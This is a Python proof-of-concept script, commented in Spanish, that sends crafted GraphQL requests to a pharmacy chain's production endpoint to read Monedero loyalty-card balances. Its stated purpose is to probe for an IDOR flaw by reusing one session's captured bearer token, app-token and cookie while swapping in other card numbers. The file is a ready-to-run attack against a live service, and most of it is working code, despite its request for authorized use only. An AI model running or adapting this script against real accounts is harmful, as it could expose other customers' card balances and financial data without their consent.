#!/usr/bin/env python3
"""
PoC - consulta de saldo/estado del Monedero del Ahorro (Farmacias del Ahorro)

CONFIRMADO con trafico real (HAR capturado con HTTP Toolkit) el 2026-12-09.
Version de la app observada en el trafico: 9.25.0(5030408).

Endpoint real:   GET https://www.fahorro.com/graphql
Campo real:      getMonederoCardStatus  (NO getBalanceCard - ese nombre
                 vino de una string del binario Dart de la 9.14.2 que
                 resulto ser de una ruta distinta/obsoleta)

Uso previsto: pruebas de seguridad AUTORIZADAS sobre tu propia cuenta/tarjeta.
NO usar contra tarjetas de terceros sin autorizacion explicita.

Antes de correrlo, captura con un proxy (HTTP Toolkit/Burp/mitmproxy) una
peticion real a getMonederoCardStatus desde la app y copia aqui:
  - BEARER_TOKEN   (header "authorization", incluye "Bearer ")
  - APP_TOKEN      (header "app-token" - rota en cada request, asi que
                    debe ser el de una peticion reciente/valida)
  - COOKIE         (header "cookie", ej. "PHPSESSID=...")
  - CARD_ID        (el numero de tarjeta Monedero a consultar)
  - EMPLOYEE_ID    (va dentro de store_details.employee en la query -
                    en el trafico capturado se mantuvo igual entre
                    llamadas de la misma sesion, parece un ID de
                    dispositivo/instalacion, no un secreto por request)

Prueba de IDOR (el objetivo real de este script):
  1. Corre con TU propio CARD_ID -> deberia regresar tu propio saldo
     (prueba de control, confirma que la peticion esta bien armada).
  2. Corre de nuevo cambiando SOLO CARD_ID a una tarjeta de PRUEBA distinta
     (nunca la de un tercero real sin autorizacion), dejando el mismo
     BEARER_TOKEN/APP_TOKEN/COOKIE de tu propia sesion.
       - Si el backend devuelve el saldo de la otra tarjeta -> confirma
         que "app-token" NO esta atado al cardId, y el endpoint es
         vulnerable a IDOR (cualquier sesion autenticada puede consultar
         el saldo de cualquier tarjeta Monedero por numero).
       - Si el backend rechaza la peticion (error de firma/autorizacion)
         -> el "app-token" probablemente SI valida el cardId, y el
         endpoint esta protegido contra este vector especifico.

pip install requests
"""

import json
from urllib.parse import quote
import requests

GRAPHQL_URL = "https://www.fahorro.com/graphql"

BEARER_TOKEN = "PON_AQUI_TU_BEARER_TOKEN"          # sin el prefijo "Bearer "
APP_TOKEN = "PON_AQUI_EL_APP-TOKEN_CAPTURADO"
COOKIE = "PHPSESSID=PON_AQUI_TU_SESSIONID"
APP_VERSION = "9.25.0(5030408)"                     # ajusta si tu app es otra version

CARD_ID = "PON_AQUI_EL_CARD_ID_A_PROBAR"
EMPLOYEE_ID = "PON_AQUI_EL_EMPLOYEE_ID_CAPTURADO"   # store_details.employee

QUERY_TEMPLATE = (
    "query{{__typename "
    "getMonederoCardStatus(cardId:\"{card_id}\","
    "store_details:{{pos:\"android {app_version}\",employee:\"{employee}\"}}) "
    "{{__typename transaction_id card card_balance card_balance_detail1 "
    "card_balance_detail2 operation_date error_id message}}}}"
)


def consultar_card_status(card_id: str) -> requests.Response:
    query = QUERY_TEMPLATE.format(
        card_id=card_id, app_version=APP_VERSION, employee=EMPLOYEE_ID
    )

    headers = {
        "authorization": f"Bearer {BEARER_TOKEN}",
        "app-token": APP_TOKEN,
        "cookie": COOKIE,
        "store": "app",
        "x-appversion": APP_VERSION,
        "content-type": "application/json",
        "accept": "*/*",
        "user-agent": "Dart/3.8 (dart:io)",
    }

    params = {
        "operationName": "null",
        "variables": "{}",
        "query": query,
    }

    url = (
        f"{GRAPHQL_URL}?operationName={params['operationName']}"
        f"&variables={quote(params['variables'])}"
        f"&query={quote(query)}"
    )

    print("--- Request ---")
    print("GET", url)
    print("Headers:", json.dumps(headers, indent=2))

    resp = requests.get(url, headers=headers, timeout=15)
    return resp


if __name__ == "__main__":
    r = consultar_card_status(CARD_ID)
    print("\n--- Response ---")
    print("Status:", r.status_code)
    try:
        print(json.dumps(r.json(), indent=2, ensure_ascii=False))
    except ValueError:
        print(r.text)
